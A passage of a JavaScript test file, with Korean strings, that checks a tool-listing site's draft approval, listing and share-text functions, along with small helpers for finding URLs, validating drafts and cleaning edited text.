  const r = await actions.unapprove(SLUG);
  assert.equal(r.code, 'conflict');
  assert.equal(readJson(draftFile(ws)).koName, '새로 올라온 초안');
  assert.ok(fs.existsSync(toolFile(ws)));
  assert.equal((await actions.unapprove('../x')).code, 'bad-slug');
  assert.equal((await actions.unapprove('nobody--nothing')).code, 'not-found');
});

test('listApproved: 승인된 글을 최근 승인순으로 돌려준다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  writeJson(toolFile(ws, OTHER_SLUG), sampleDraft({ slug: OTHER_SLUG, fullName: 'Thysrael/Horizon', koName: '어제 승인한 글', review: { status: 'approved', approvedAt: '2026-12-26T09:00:00+09:00', easeConfirmed: false, copyButtonAllowed: false } }));
  await actions.approve(SLUG, { checked: ALL_CHECKED, easeConfirmed: true });
  const list = await actions.listApproved();
  assert.deepEqual(list.map((a) => a.slug), [SLUG, OTHER_SLUG]);
  assert.equal(list[0].easeConfirmed, true);
  assert.equal(list[0].path, `/tool/${SLUG}/`);
  assert.equal(list[1].rank, 1);
});

// ───────────────────────── shareBundle ─────────────────────────

test('shareBundle: 오늘 목록에서 승인된 글만, 오늘 순위순으로 이름·한 문장·주소를 넣는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  // 오늘 1위(승인됨), 오늘 2위(아직 초안), 오늘 목록에 없는 승인 글
  writeJson(toolFile(ws, OTHER_SLUG), sampleDraft({ slug: OTHER_SLUG, fullName: 'Thysrael/Horizon', koName: '매일 뉴스 브리핑', what: '새 소식을 모아 요약해 줍니다.', review: { status: 'approved', approvedAt: '2026-12-27T08:00:00+09:00' } }));
  writeJson(toolFile(ws, 'someone--not-today'), sampleDraft({ slug: 'someone--not-today', koName: '오늘 목록에 없는 글', review: { status: 'approved', approvedAt: '2026-12-20T08:00:00+09:00' } }));

  let r = await actions.shareBundle({ disclose: false });
  assert.equal(r.ok, true);
  assert.equal(r.count, 1);
  assert.equal(r.total, 2);
  assert.ok(r.text.includes('1. 매일 뉴스 브리핑\n새 소식을 모아 요약해 줍니다.\nhttps://tools.example.kr/tool/thysrael--horizon/'));
  assert.ok(!r.text.includes('링크드인')); // 승인 전 초안은 넣지 않습니다.
  assert.ok(!r.text.includes('오늘 목록에 없는 글'));
  assert.ok(!r.text.includes(DISCLOSE_LINE));
  assert.ok(r.text.includes('12월 27일'));
  assert.deepEqual(r.warnings, []);

  await actions.approve(SLUG, { checked: ALL_CHECKED });
  r = await actions.shareBundle({ disclose: false });
  assert.equal(r.count, 2);
  assert.ok(r.text.indexOf('1. 매일 뉴스 브리핑') < r.text.indexOf('2. 링크드인 글쓰기 도우미 묶음'));
  assert.ok(r.text.includes(`https://tools.example.kr/tool/${SLUG}/`));
});

test('shareBundle: disclose 가 참이면 첫 줄에 고지 문장을 넣는다', async (t) => {
  const { ws, actions } = setup();
  t.after(ws.cleanup);
  await actions.approve(SLUG, { checked: ALL_CHECKED });
  const on = await actions.shareBundle({ disclose: true });
  assert.equal(on.text.split('\n')[0], '제가 만든 사이트이고 광고가 붙어 있습니다.');
  const off = await actions.shareBundle({ disclose: false });
  assert.notEqual(off.text.split('\n')[0], DISCLOSE_LINE);
  assert.ok(!off.text.includes('광고'));
  const none = await actions.shareBundle();
  assert.ok(!none.text.includes(DISCLOSE_LINE));
});

test('shareBundle: 승인된 글이 없으면 빈 글과 안내를 돌려주고, 주소가 localhost 면 알려 준다', async (t) => {
  const { ws, actions } = setup({ site: { url: 'http://localhost:4321', launched: false, ads: { enabled: false } } });
  t.after(ws.cleanup);
  const empty = await actions.shareBundle({ disclose: true });
  assert.equal(empty.count, 0);
  assert.equal(empty.text, '');
  assert.ok(empty.message);
  assert.equal(empty.warnings.length, 3); // localhost 주소, 출시 전, 광고 꺼짐

  const noSnapshot = makeWorkspace();
  t.after(noSnapshot.cleanup);
  const r = await createActions({ dirs: noSnapshot.dirs, config: fakeConfig(), validator: null, forbidden: null }).shareBundle({ disclose: false });
  assert.equal(r.count, 0);
  assert.equal(r.text, '');
});

// ───────────────────────── 작은 함수들 ─────────────────────────

test('findAddresses: 주소와 도메인을 찾고, 파일 이름은 주소로 보지 않는다', () => {
  assert.deepEqual(findAddresses('https://claude.ai에 들어가 example.com/docs 를 봅니다. (http://a.b.io/x).'), ['https://claude.ai', 'http://a.b.io/x', 'example.com/docs']);
  assert.deepEqual(findAddresses('SKILL.md 와 run.py, setup.exe, Node.js, v1.2.3 은 주소가 아닙니다.'), []);
  assert.deepEqual(findAddresses('문의는 me@example.com 으로.'), []);
});

test('checkDraft: 글 안의 slug 가 파일 이름과 다르면 문제로 본다', () => {
  const problems = checkDraft(sampleDraft({ slug: 'other--repo' }), { slug: SLUG, readme: README, config: fakeConfig() });
  assert.ok(problems.some((p) => p.field === 'slug'));
  assert.deepEqual(checkDraft(sampleDraft(), { slug: SLUG, readme: README, config: fakeConfig() }), []);
});

test('applyChanges: 줄바꿈과 제어 문자는 빈칸으로 바꾸고, copy 는 안쪽 빈칸을 그대로 둔다', () => {
  const { next, problems } = applyChanges(sampleDraft(), { what: '첫 줄\n둘째 줄\u0000끝', howto: { steps: [{ text: '붙여 넣습니다.', find: '', copy: '  a   b\r\nc  ' }] } }, fakeConfig());
  assert.deepEqual(problems, []);
  assert.equal(next.what, '첫 줄 둘째 줄 끝');
  assert.equal(next.howto.steps[0].copy, 'a   b\nc');
});
